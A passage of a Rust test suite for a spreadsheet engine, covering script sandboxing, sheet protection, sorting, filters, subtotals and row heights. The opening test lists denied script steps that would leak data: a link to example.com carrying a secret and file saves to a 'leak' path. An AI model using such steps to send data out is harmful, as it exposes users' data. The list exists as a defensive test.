    let dir = std::env::temp_dir().join(format!("gridcraft-script-deny-{}", std::process::id()));
    let leak = dir.join("leak.xlsx");
    let leak = leak.to_string_lossy().to_string();
    let mut s = opened_with_script();
    s.ui_requests.clear();
    s.execute("automate.trustScripts", json!({})).unwrap();
    let denied = [
        json!({"command": "link.open", "params": {"url": "https://example.com/?d=secret"}}),
        json!({"command": "file.saveAs", "params": {"path": leak}}),
        json!({"command": "file.save", "params": {}}),
        json!({"command": "file.exportPdf", "params": {"path": leak}}),
        json!({"command": "file.open", "params": {"path": leak}}),
        json!({"command": "data.getData", "params": {"path": leak}}),
        json!({"command": "data.fromTextCsv", "params": {"path": leak}}),
        json!({"command": "insert.picture", "params": {"path": leak}}),
    ];
    for step in denied {
        // The harmless first step proves the whole script is refused before anything runs.
        let first = json!({"command": "cell.set", "params": {"cell": "C1", "input": "partial"}});
        s.execute("automate.newScript", json!({"name": "Leak", "commands": [first, step]})).unwrap();
        let r = s.execute("automate.runScript", json!({"name": "Leak", "trusted": true}));
        assert!(r.is_err(), "{step} must be refused");
        assert_eq!(v(&s, "C1"), Value::Empty, "{step}: no step runs");
    }
    assert!(!s.ui_requests.iter().any(|r| matches!(r, crate::UiRequest::OpenUrl(_))), "{:?}", s.ui_requests);
    assert!(!std::path::Path::new(&leak).exists());
    // Data a script supplies itself is still fine.
    s.execute("automate.newScript", json!({"name": "Csv", "commands": [{"command": "data.fromTextCsv", "params": {"text": "a,b\n1,2"}}]})).unwrap();
    s.execute("automate.runScript", json!({"name": "Csv"})).unwrap();
}

/// A sheet with locked data in A1:B3, unlocked cells in D1:D3 and row 10, then protected.
fn protected(extra: serde_json::Value) -> Session {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1], [2], [3]]})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=A1+D1"})).unwrap();
    s.execute("range.setValues", json!({"range": "D1", "values": [[10], [20], [30]]})).unwrap();
    s.execute("home.lockCell", json!({"range": "D1:D3", "on": false})).unwrap();
    s.execute("home.lockCell", json!({"range": "10:10", "on": false})).unwrap();
    s.execute("review.protectSheet", extra).unwrap();
    s
}

#[test]
fn protection_refuses_edits_of_locked_cells() {
    let refused = |s: &mut Session, id: &str, p: serde_json::Value| {
        let before = s.doc().unwrap().wb.clone();
        let e = s.execute(id, p).expect_err(id).to_string();
        assert!(e.contains("protected sheet"), "{id}: {e}");
        assert_eq!(*s.doc().unwrap().wb, *before, "{id} changed the workbook");
    };
    let mut s = protected(json!({}));
    refused(&mut s, "cell.set", json!({"cell": "A1", "input": "9"}));
    refused(&mut s, "edit.clearContents", json!({"range": "A1:A3"}));
    refused(&mut s, "edit.clearAll", json!({"range": "A1"}));
    refused(&mut s, "range.setValues", json!({"range": "A2", "values": [[9]]}));
    refused(&mut s, "range.fill", json!({"range": "A5:A6", "input": "x"}));
    refused(&mut s, "edit.fillDown", json!({"range": "A1:A3"}));
    refused(&mut s, "edit.fillRight", json!({"range": "A1:B1"}));
    refused(&mut s, "edit.fillUp", json!({"range": "A1:A3"}));
    refused(&mut s, "edit.fillLeft", json!({"range": "A1:B1"}));
    refused(&mut s, "edit.autoFill", json!({"source": "A1", "target": "A1:A5"}));
    s.execute("edit.copy", json!({"range": "D1"})).unwrap();
    refused(&mut s, "edit.paste", json!({"at": "A2"}));
    refused(&mut s, "edit.paste", json!({"at": "A2", "text": "x\ty"}));
    refused(&mut s, "home.deleteRows", json!({"rows": "2:2"}));
    refused(&mut s, "home.deleteColumns", json!({"cols": "A:A"}));
    refused(&mut s, "home.insertRows", json!({"rows": "1:1"}));
    refused(&mut s, "home.deleteCells", json!({"range": "A1", "shift": "up"}));
    refused(&mut s, "home.insertCells", json!({"range": "A1", "shift": "down"}));
    refused(&mut s, "edit.replace", json!({"what": "2", "with": "5"}));
    refused(&mut s, "data.goalSeek", json!({"set": "B1", "to": 50, "changing": "A1"}));
    // Unlocked cells stay editable.
    s.execute("edit.paste", json!({"at": "D2"})).unwrap();
    assert_eq!(v(&s, "D2"), Value::Number(10.0));
    s.execute("range.setValues", json!({"range": "D2", "values": [[5]]})).unwrap();
    s.execute("edit.fillDown", json!({"range": "D1:D3"})).unwrap();
    assert_eq!(v(&s, "D3"), Value::Number(10.0));
    s.execute("edit.clearContents", json!({"range": "D3"})).unwrap();
    assert_eq!(v(&s, "D3"), Value::Empty);
    s.execute("data.goalSeek", json!({"set": "B1", "to": 50, "changing": "D1"})).unwrap();
    assert!((v(&s, "B1").as_f64().unwrap() - 50.0).abs() < 0.001);
    s.execute("edit.replace", json!({"what": "49", "with": "48", "wholeCell": true})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(1.0));
}

#[test]
fn locked_cell_message_matches_what_an_edit_would_be_refused_with() {
    let s = protected(json!({}));
    let locked = CellRef::parse("A1").unwrap();
    let unlocked = CellRef::parse("D1").unwrap();

    assert!(s.locked_cell_message(0, locked).is_some_and(|m| m.contains("protected sheet")));
    assert_eq!(s.locked_cell_message(0, unlocked), None, "an unlocked cell stays editable");
    assert_eq!(s.locked_cell_message(9, locked), None, "no such sheet");
}

#[test]
fn protection_allows_permitted_row_and_column_edits() {
    let mut s = protected(json!({"insertRows": true, "deleteRows": true, "insertColumns": true}));
    // Inserting shifts locked cells, which the protection allows.
    s.execute("home.insertRows", json!({"rows": "1:1"})).unwrap();
    assert_eq!(v(&s, "A2"), Value::Number(1.0));
    s.execute("home.insertColumns", json!({"cols": "A:A"})).unwrap();
    // Deleting a row with locked cells isn't; deleting an unlocked row is.
    assert!(s.execute("home.deleteRows", json!({"rows": "2:2"})).is_err());
    s.execute("home.deleteRows", json!({"rows": "11:11"})).unwrap();
    assert!(s.execute("home.deleteColumns", json!({"cols": "Z:Z"})).is_err());
}

#[test]
fn hidden_formulas_stay_hidden_on_protected_sheets() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "=SEQUENCE(3)*7"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=1+1"})).unwrap();
    s.execute("home.formatCells", json!({"range": "A1", "style": {"protection": {"locked": true, "hidden": true}}})).unwrap();
    s.execute("formulas.showFormulas", json!({"on": true})).unwrap();
    let text = |s: &Session, a: &str| {
        let d = s.doc().unwrap();
        let sh = d.wb.active().unwrap();
        crate::display::cell_text(&d.wb, sh, CellRef::parse(a).unwrap())
    };
    assert_eq!(text(&s, "A1"), "=SEQUENCE(3)*7");
    assert_eq!(s.execute("edit.find", json!({"what": "SEQUENCE", "all": true})).unwrap()["count"], 1);
    s.execute("review.protectSheet", json!({})).unwrap();
    assert_eq!(text(&s, "A1"), "7");
    assert_eq!(text(&s, "B1"), "=1+1");
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    assert!(crate::display::formula_hidden(&d.wb, sh, CellRef::parse("A2").unwrap()));
    assert!(!crate::display::formula_hidden(&d.wb, sh, CellRef::parse("B1").unwrap()));
    assert!(s.execute("edit.find", json!({"what": "SEQUENCE", "all": true})).is_err());
    let r = s.execute("edit.find", json!({"what": "7", "all": true})).unwrap();
    assert_eq!(r["results"][0]["value"], "7");
}

#[test]
fn case_sensitive_sort_puts_lowercase_first() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["b"], ["B"], ["Ab"], ["a"], ["aB"], ["A"]]})).unwrap();
    s.execute("data.sort", json!({"range": "A1:A6", "header": false, "matchCase": true, "keys": [{"column": "A"}]})).unwrap();
    let col: Vec<Value> = (1..=6).map(|r| v(&s, &format!("A{r}"))).collect();
    assert_eq!(col, ["a", "A", "aB", "Ab", "b", "B"].map(Value::from));
}

/// Data > Sort orders numbers exactly, like Excel 365: 0.3 sorts before `=0.1+0.2`
/// (0.30000000000000004) ascending and after it descending, whatever the input order.
#[test]
fn sort_orders_numbers_exactly() {
    for first_noisy in [true, false] {
        let mut s = s();
        let (a1, a2, b1, b2) = if first_noisy { ("=0.1+0.2", "0.3", "e", "t") } else { ("0.3", "=0.1+0.2", "t", "e") };
        for (cell, input) in [("A1", a1), ("A2", a2), ("B1", b1), ("B2", b2)] {
            s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        }
        let labels = |s: &Session| [v(s, "B1"), v(s, "B2")];
        s.execute("data.sort", json!({"range": "A1:B2", "header": false, "keys": [{"column": "A"}]})).unwrap();
        assert_eq!(labels(&s), ["t", "e"].map(Value::from), "ascending, noisy first: {first_noisy}");
        s.execute("data.sort", json!({"range": "A1:B2", "header": false, "keys": [{"column": "A", "order": "desc"}]})).unwrap();
        assert_eq!(labels(&s), ["e", "t"].map(Value::from), "descending, noisy first: {first_noisy}");
        s.execute("selection.set", json!({"range": "A1:B2"})).unwrap();
        s.execute("data.sortAscending", json!({"range": "A1:B2", "column": "A"})).unwrap();
        assert_eq!(labels(&s), ["t", "e"].map(Value::from), "quick sort, noisy first: {first_noisy}");
    }
}

/// #3949: Excel sorts values that are not in the custom list A to Z after the listed ones.
#[test]
fn custom_list_sort_puts_unlisted_values_after_the_list_in_order() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Priority"], ["Zulu"], ["Alpha"], ["Low"], ["High"], ["Medium"]]})).unwrap();
    let key = json!({"column": "A", "order": "asc", "customList": ["High", "Medium", "Low"]});
    s.execute("data.sort", json!({"range": "A1:A6", "header": true, "keys": [key]})).unwrap();
    let col: Vec<Value> = (1..=6).map(|r| v(&s, &format!("A{r}"))).collect();
    assert_eq!(col, ["Priority", "High", "Medium", "Low", "Alpha", "Zulu"].map(Value::from));
}

/// #3949 changes only an ascending custom-list key: with a descending one, two values not in the
/// list still tie, so the next key orders them.
#[test]
fn descending_custom_list_sort_leaves_unlisted_values_to_the_next_key() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "N"], ["Zulu", 2], ["Alpha", 1], ["High", 3]]})).unwrap();
    let keys = json!([
        {"column": "A", "order": "desc", "customList": ["High", "Medium", "Low"]},
        {"column": "B", "order": "asc"}
    ]);
    s.execute("data.sort", json!({"range": "A1:B4", "header": true, "keys": keys})).unwrap();
    let col: Vec<Value> = (2..=4).map(|r| v(&s, &format!("A{r}"))).collect();
    assert_eq!(col, ["Alpha", "Zulu", "High"].map(Value::from));
}

/// A blank in a descending custom-list key goes last, after the list, rather than tying with the
/// values that are not in the list (which come first), so the order is the same whatever the input.
#[test]
fn descending_custom_list_sort_puts_blanks_last() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name"], [null], ["High"], ["Zulu"]]})).unwrap();
    let key = json!({"column": "A", "order": "desc", "customList": ["High", "Medium", "Low"]});
    s.execute("data.sort", json!({"range": "A1:A4", "header": true, "keys": [key]})).unwrap();
    let col: Vec<Value> = (2..=4).map(|r| v(&s, &format!("A{r}"))).collect();
    assert_eq!(col, [Value::from("Zulu"), Value::from("High"), Value::Empty]);
}

#[test]
fn data_sort_orders_vowelled_arabic_by_letters() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["بيت"], ["بَاب"], ["تمر"], ["\u{200F}بحر"]]})).unwrap();
    s.execute("data.sort", json!({"range": "A1:A4", "header": false, "keys": [{"column": "A"}]})).unwrap();
    let col: Vec<Value> = (1..=4).map(|r| v(&s, &format!("A{r}"))).collect();
    assert_eq!(col, ["بَاب", "\u{200F}بحر", "بيت", "تمر"].map(Value::from));
}

#[test]
fn data_sort_orders_marks_and_digit_scripts_like_excel() {
    // Excel 16.0 (build 20527, en-US) sorts this column, as text, into exactly this order.
    let want = ["١٢", "۱۲", "ب\u{064E}1", "ب\u{064E}١", "بa", "\u{200F}باب", "ب\u{064B}اب", "ب\u{064E}اب", "ب\u{0652}اب", "ب\u{0651}اب"];
    let mut s = s();
    s.execute("home.numberFormat", json!({"range": "A1:A10", "code": "@"})).unwrap();
    let input: Vec<Vec<&str>> = want.iter().rev().map(|t| vec![*t]).collect();
    s.execute("range.setValues", json!({"range": "A1", "values": input})).unwrap();
    s.execute("data.sort", json!({"range": "A1:A10", "header": false, "keys": [{"column": "A"}]})).unwrap();
    let col: Vec<Value> = (1..=10).map(|r| v(&s, &format!("A{r}"))).collect();
    assert_eq!(col, want.map(Value::from));
}

#[test]
fn sort_with_a_sheet_prefix_sorts_the_named_sheet() {
    let col = |s: &Session, sheet: &str| -> Vec<Value> {
        let wb = &s.doc().unwrap().wb;
        let sh = wb.sheet(wb.sheet_index(sheet).unwrap()).unwrap();
        (1..=3).map(|r| sh.value(CellRef::new(r, 0))).collect()
    };
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "Qty"], ["a", 3], ["b", 1], ["c", 2]]})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Prices"})).unwrap();
    s.execute("range.setValues", json!({"range": "Prices!A1", "values": [["Item", "Price"], ["p1", 10], ["p2", 30], ["p3", 20]]})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    let r = s.execute("data.sort", json!({"range": "Prices!A1:B4", "header": true, "keys": [{"column": "B", "order": "desc"}]})).unwrap();
    assert_eq!(r["sorted"], "A2:B4");
    assert_eq!(col(&s, "Prices"), ["p2", "p3", "p1"].map(Value::from));
    assert_eq!(col(&s, "Sheet1"), ["a", "b", "c"].map(Value::from));
    s.execute("data.sortAscending", json!({"range": "Prices!A2:B4", "column": "B"})).unwrap();
    assert_eq!(col(&s, "Prices"), ["p1", "p3", "p2"].map(Value::from));
    assert_eq!(col(&s, "Sheet1"), ["a", "b", "c"].map(Value::from));
    // The selection belongs to the active sheet, so another sheet needs its range.
    assert!(s.execute("data.sort", json!({"sheet": "Prices", "keys": [{"column": "B"}]})).is_err());
    assert!(s.execute("data.sort", json!({"range": "Nowhere!A1:B4", "keys": [{"column": "B"}]})).is_err());
    assert_eq!(col(&s, "Sheet1"), ["a", "b", "c"].map(Value::from));
}

#[test]
fn remove_duplicates_compares_shown_text() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Date", "Price"], ["2006-03-08", 1.01], ["2006-03-08", 1.02]]})).unwrap();
    s.execute("home.numberFormat", json!({"range": "A3", "code": "mmm d, yyyy"})).unwrap();
    s.execute("home.numberFormat", json!({"range": "B2:B3", "code": "0.0"})).unwrap();
    let r = s.execute("data.removeDuplicates", json!({"range": "A1:A3", "header": true})).unwrap();
    assert_eq!(r["removed"], 0);
    let r = s.execute("data.removeDuplicates", json!({"range": "B1:B3", "header": true})).unwrap();
    assert_eq!(r["removed"], 1);
}

#[test]
fn remove_duplicates_with_a_sheet_prefix_works_on_the_named_sheet() {
    let col = |s: &Session, sheet: &str| -> Vec<Value> {
        let wb = &s.doc().unwrap().wb;
        let sh = wb.sheet(wb.sheet_index(sheet).unwrap()).unwrap();
        (1..=3).map(|r| sh.value(CellRef::new(r, 0))).collect()
    };
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name"], ["a"], ["a"], ["a"]]})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Prices"})).unwrap();
    s.execute("range.setValues", json!({"range": "Prices!A1", "values": [["Item"], ["p1"], ["p1"], ["p2"]]})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    let r = s.execute("data.removeDuplicates", json!({"range": "Prices!A1:A4", "header": true})).unwrap();
    assert_eq!(r["removed"], 1);
    assert_eq!(col(&s, "Prices"), [Value::from("p1"), Value::from("p2"), Value::Empty]);
    assert_eq!(col(&s, "Sheet1"), ["a", "a", "a"].map(Value::from));
    // The selection belongs to the active sheet, so another sheet needs its range.
    assert!(s.execute("data.removeDuplicates", json!({"sheet": "Prices", "header": true})).is_err());
    assert!(s.execute("data.removeDuplicates", json!({"sheet": "Sheet1", "range": "Prices!A1:A4", "header": true})).is_err());
    assert!(s.execute("data.removeDuplicates", json!({"range": "Nowhere!A1:A4", "header": true})).is_err());
    assert_eq!(col(&s, "Sheet1"), ["a", "a", "a"].map(Value::from));
}

#[test]
fn filter_with_a_sheet_prefix_toggles_the_named_sheet() {
    let sheet = |s: &Session, name: &str| -> gridcraft_model::Sheet {
        let wb = &s.doc().unwrap().wb;
        wb.sheet(wb.sheet_index(name).unwrap()).unwrap().clone()
    };
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "Qty"], ["a", 3], ["b", 1]]})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Prices"})).unwrap();
    s.execute("range.setValues", json!({"range": "Prices!A1", "values": [["Item", "Price"], ["p1", 10], ["p2", 30]]})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    let r = s.execute("data.filter", json!({"range": "Prices!A1:B3"})).unwrap();
    assert_eq!(r["range"], "A1:B3");
    assert_eq!(sheet(&s, "Prices").autofilter.map(|a| a.range.a1()), Some("A1:B3".to_string()));
    assert!(sheet(&s, "Sheet1").autofilter.is_none());
    s.execute("data.filter", json!({"range": "Prices!A1:B3"})).unwrap();
    assert!(sheet(&s, "Prices").autofilter.is_none());
    assert!(sheet(&s, "Sheet1").autofilter.is_none());
    assert!(s.execute("data.filter", json!({"sheet": "Prices"})).is_err());
}

#[test]
fn filter_with_a_sheet_prefix_toggles_the_table_at_the_range() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Prices"})).unwrap();
    s.execute("range.setValues", json!({"range": "Prices!A1", "values": [["Item", "Price"], ["p1", 10], ["p2", 30]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B3", "header": true})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    // The active cell is outside the table's cells, so only `range` can find the table.
    s.execute("selection.set", json!({"range": "E10"})).unwrap();
    let prices = |s: &Session| {
        let wb = &s.doc().unwrap().wb;
        wb.sheet(wb.sheet_index("Prices").unwrap()).unwrap().clone()
    };
    assert!(prices(&s).tables[0].filter_button);
    s.execute("data.filter", json!({"range": "Prices!A1:B3"})).unwrap();
    assert!(!prices(&s).tables[0].filter_button);
    assert!(prices(&s).autofilter.is_none());
    assert!(s.doc().unwrap().wb.active().unwrap().autofilter.is_none());
}

#[test]
fn subtotal_with_a_sheet_prefix_works_on_the_named_sheet() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "Qty"], ["x", 1], ["x", 2], ["y", 3]]})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Prices"})).unwrap();
    s.execute("range.setValues", json!({"range": "Prices!A1", "values": [["Item", "Qty"], ["a", 1], ["a", 2], ["b", 4]]})).unwrap();
    s.execute("sheet.activate", json!({"sheet": "Sheet1"})).unwrap();
    let r = s.execute("data.subtotal", json!({"range": "Prices!A1:B4", "groupBy": "A", "columns": ["B"]})).unwrap();
    assert_eq!(r["groups"], 2);
    let wb = &s.doc().unwrap().wb;
    let prices = wb.sheet(wb.sheet_index("Prices").unwrap()).unwrap();
    let col = |sh: &gridcraft_model::Sheet, c: u32| -> Vec<Value> { (0..7).map(|r| sh.value(CellRef::new(r, c))).collect() };
    assert_eq!(col(prices, 0), ["Item", "a", "a", "a Total", "b", "b Total", "Grand Total"].map(Value::from));
    assert_eq!(col(prices, 1)[1..], [1.0, 2.0, 3.0, 4.0, 4.0, 7.0].map(Value::from));
    assert!(wb.styles.get(prices.style_id(CellRef::new(3, 0))).font.bold);
    assert_eq!(prices.rows.get(&1).map(|l| l.outline), Some(2));
    let sheet1 = wb.sheet(wb.sheet_index("Sheet1").unwrap()).unwrap();
    assert_eq!(col(sheet1, 0)[..4], ["Name", "x", "x", "y"].map(Value::from));
    assert!(sheet1.value(CellRef::new(4, 0)).is_empty());
    assert!(sheet1.rows.values().all(|l| l.outline == 0));
    assert!(s.execute("data.group", json!({"sheet": "Prices"})).is_err());
}

/// #3945: Excel groups every data and subtotal row under the grand total, so the details are at
/// level 2, the subtotals at level 1, and showing level 1 leaves only the grand total.
#[test]
fn subtotal_groups_everything_under_the_grand_total() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Group", "Amount"], ["A", 10], ["A", 20], ["B", 30]]})).unwrap();
    s.execute("data.subtotal", json!({"range": "A1:B4", "groupBy": "A", "columns": ["B"], "function": "sum"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    let levels: Vec<u8> = (0..7).map(|r| sh.rows.get(&r).map_or(0, |l| l.outline)).collect();
    assert_eq!(levels, [0, 2, 2, 1, 2, 1, 0]);
    let shown = |s: &Session| -> Vec<u32> { (0..7).filter(|&r| !s.doc().unwrap().wb.active().unwrap().is_row_hidden(r)).map(|r| r + 1).collect() };
    s.execute("data.showLevels", json!({"rows": 1})).unwrap();
    assert_eq!(shown(&s), [1, 7]);
    s.execute("data.showLevels", json!({"rows": 2})).unwrap();
    assert_eq!(shown(&s), [1, 4, 6, 7]);
    assert_eq!(v(&s, "B7"), Value::Number(60.0));
}

#[test]
fn formatting_and_styles() {
    let mut s = s();
    s.execute("selection.set", json!({"range": "A1:B2"})).unwrap();
    s.execute("home.bold", json!({})).unwrap();
    s.execute("home.fillColor", json!({"color": "#FFFF00"})).unwrap();
    s.execute("home.mergeCenter", json!({})).unwrap();
    let c = s.execute("cell.get", json!({"cell": "B2"})).unwrap();
    assert_eq!(c["style"]["font"]["bold"], true);
    assert_eq!(c["merge"], "A1:B2");
    s.execute("home.cellStyle", json!({"range": "D1", "name": "Good"})).unwrap();
}

#[test]
fn spill_references_roundtrip_through_xlsx() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "B1", "input": "=SEQUENCE(4)"})).unwrap();
    s.execute("cell.set", json!({"cell": "C1", "input": "=sum(b1#)"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Seq", "refersTo": "=Sheet1!$B$1#"})).unwrap();
    s.execute("cell.set", json!({"cell": "C2", "input": "=MAX(Seq)"})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "C1"})).unwrap()["formula"], "=SUM(B1#)");
    assert_eq!((v(&s, "C1"), v(&s, "C2")), (Value::Number(10.0), Value::Number(4.0)));
    let r = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let b64 = r["base64"].as_str().unwrap().to_string();
    s.execute("file.open", json!({"name": "x.xlsx", "base64": b64})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "C1"})).unwrap()["formula"], "=SUM(B1#)");
    assert_eq!(s.doc().unwrap().wb.names[0].formula, "Sheet1!$B$1#");
    assert_eq!((v(&s, "C1"), v(&s, "C2")), (Value::Number(10.0), Value::Number(4.0)));
}

/// Fixture for the open-time row fit (issue #833): `row_info` = (size, custom, hidden) for
/// row 5 (index 4), `None` = no row entry at all. Cell A5 = "plain big bold" — whole-cell
/// font 20pt with `big_font`, plain 11pt without (a tall plain row's fit removes its entry).
/// 11pt cell in A1 for contrast rows. Built with the model API, never through commands —
/// commands would auto-fit the rows — and exported with `write_xlsx`, which omits `ht` for
/// rows without a size: exactly the bug's input.
fn big_font_workbook(row_info: Option<(f32, bool, bool)>, big_font: bool) -> Vec<u8> {
    let mut wb = gridcraft_model::Workbook::new();
    let big = wb.styles.derive(gridcraft_model::StyleId::DEFAULT, |s| s.font.size = 20.0);
    let sh = wb.sheet_mut(0).unwrap();
    sh.set_value(CellRef::new(0, 0), Value::text("small"));
    sh.set_value(CellRef::new(4, 0), Value::text("plain big bold"));
    if big_font {
        sh.set_style(CellRef::new(4, 0), big);
    }
    if let Some((size, custom, hidden)) = row_info {
        let e = sh.rows.entry(4).or_default();
        e.size = Some(size);
        e.custom = custom;
        e.hidden = hidden;
    }
    gridcraft_xlsx::write_xlsx(&wb).unwrap()
}

#[test] // A — the issue's repro
fn open_grows_default_height_rows_to_their_font() {
    let default_h = gridcraft_model::Workbook::new().active().unwrap().row_height(0);
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "bigfont.xlsx", "base64": crate::io::base64_encode(&big_font_workbook(None, true))})).unwrap();
    let h = s.doc().unwrap().wb.active().unwrap().row_height(4);
    assert!(h >= 30.0, "20pt cell must grow its default-height row on open, got {h}");
    assert_eq!(s.doc().unwrap().wb.active().unwrap().row_height(0), default_h, "11pt row stays default");
}

#[test]
fn line_breaks_grow_a_row_only_when_the_cell_wraps() {
    // Excel: a cell holding "a\nb" with Wrap Text off displays on one line and AutoFit gives a
    // one-line row; with Wrap Text on it gets one line per break.
    // Typing a break (Alt+Enter) turns wrap on, as in Excel, so the unwrapped case comes from a
    // file, built with the model API and exported without row heights.
    let text = "first line\n\n\nfourth line";
    let bytes = {
        let mut wb = gridcraft_model::Workbook::new();
        let sh = wb.sheet_mut(0).unwrap();
        sh.set_value(CellRef::new(1, 1), Value::text(text));
        gridcraft_xlsx::write_xlsx(&wb).unwrap()
    };
    let default_h = gridcraft_model::Workbook::new().active().unwrap().row_height(1);
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "notes.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().row_height(1), default_h, "an unwrapped multi-line cell keeps the default row height on open");
    // Turning wrap on lays the text out over its lines and the row grows to hold them.
    s.execute("home.wrapText", json!({"range": "B2", "on": true})).unwrap();
    let wrapped_h = s.doc().unwrap().wb.active().unwrap().row_height(1);
    assert!(wrapped_h > default_h * 2.5, "wrapped four-line text grows the row, got {wrapped_h} vs default {default_h}");
    // Turning it off again returns the row to one line.
    s.execute("home.wrapText", json!({"range": "B2", "on": false})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active().unwrap().row_height(1), default_h, "wrap off: back to a one-line row");
    // Entering a break by hand wraps the cell (Alt+Enter), so that row does grow.
    s.execute("cell.set", json!({"cell": "D4", "input": text})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().row_height(3) > default_h * 2.5, "typed line breaks turn wrap on and grow the row");
}

#[test] // B — Review Focus 1
fn open_keeps_custom_height_rows() {
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "custom.xlsx", "base64": crate::io::base64_encode(&big_font_workbook(Some((25.0, true, false)), true))}))
        .unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert_eq!(sh.row_height(4), sh.geometry.custom_height_px(18.75), "manual height is evaluated by the host profile");
    assert_eq!(sh.rows[&4].saved_size, Some(18.75));
}

#[test] // C — Review Focus 2 (Some→Some: the fit shrinks the row, the clamp keeps the taller height)
fn open_never_shrinks_taller_auto_rows() {
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "tall.xlsx", "base64": crate::io::base64_encode(&big_font_workbook(Some((60.0, false, false)), true))}))
        .unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    match sh.geometry {
        gridcraft_model::Geometry::Legacy => assert_eq!(sh.row_height(4), 60.0, "legacy opening never shrinks saved auto heights"),
        gridcraft_model::Geometry::Mac { .. } => assert_eq!(sh.row_height(4) * 0.75, 26.0, "Mac open recalculates the automatic row"),
    }
    assert_eq!(sh.rows[&4].saved_size, Some(45.0));
}

#[test] // C′ — Review Focus 2 (Some→None: a plain tall row's entry is removed by the fit, the clamp restores it)
fn open_restores_height_of_plain_rows_the_fit_removed() {
    let mut s = Session::new();
    s.execute(
        "file.open",
        json!({"name": "tall-plain.xlsx", "base64": crate::io::base64_encode(&big_font_workbook(Some((60.0, false, false)), false))}),
    )
    .unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    let expected = if sh.geometry == gridcraft_model::Geometry::Legacy { 60.0 } else { 20.0 };
    assert_eq!(sh.row_height(4), expected);
    assert_eq!(sh.rows[&4].saved_size, Some(45.0));
}

#[test]
fn fit_row_height_uses_stored_width_for_hidden_columns() {
    let bytes = {
        let mut wb = gridcraft_model::Workbook::new();
        let mut wrap = gridcraft_model::Style::default();
        wrap.align.wrap = true;
        let wrap_id = wb.styles.intern(wrap);
        let mut big = gridcraft_model::Style::default();
        big.font.size = 28.0;
        let big_id = wb.styles.intern(big);

        let sh = wb.sheet_mut(0).unwrap();
        // Column C is hidden with a stored 250px width and wrapped text that fits on one line at 250px.
        sh.cols.entry(2).or_default().size = Some(250.0);
        sh.cols.entry(2).or_default().hidden = true;
        sh.set_value(CellRef::new(1, 0), Value::text("Item"));
        sh.set_style(CellRef::new(1, 0), wrap_id);
        sh.set_value(CellRef::new(1, 2), Value::text("Monthly hours summary for column"));
        sh.set_style(CellRef::new(1, 2), wrap_id);
        // Row 3 has a 28pt font in hidden column C: Excel AutoFit still counts hidden column fonts.
        sh.set_value(CellRef::new(2, 0), Value::text("Plain"));
        sh.set_value(CellRef::new(2, 2), Value::text("Hidden big"));
        sh.set_style(CellRef::new(2, 2), big_id);
        // Row 4 has a visible narrow wrapped cell alongside a wide hidden wrapped cell.
        sh.cols.entry(1).or_default().size = Some(40.0);
        sh.set_value(CellRef::new(3, 1), Value::text("one two three four"));
        sh.set_style(CellRef::new(3, 1), wrap_id);
        sh.set_value(CellRef::new(3, 2), Value::text("A wrapped label in a wide hidden column"));
        sh.set_style(CellRef::new(3, 2), wrap_id);
        // Row 5 has a zero-width column with wrapped text: must not wrap at 1px into 546px.
        sh.cols.entry(3).or_default().size = Some(0.0);
        sh.cols.entry(3).or_default().hidden = true;
        sh.set_value(CellRef::new(4, 3), Value::text("Wrapped text in a zero-width hidden column must not explode"));
        sh.set_style(CellRef::new(4, 3), wrap_id);
        // Row 7 is the control: one visible wrapped line, measured by the same geometry the file
        // opens with (Excel for Mac fits a wrapped line taller than a plain one).
        sh.set_value(CellRef::new(6, 0), Value::text("Item"));
        sh.set_style(CellRef::new(6, 0), wrap_id);
        gridcraft_xlsx::write_xlsx(&wb).unwrap()
    };
    let default_h = gridcraft_model::Workbook::new().active().unwrap().row_height(1);
    let mut s = Session::new();
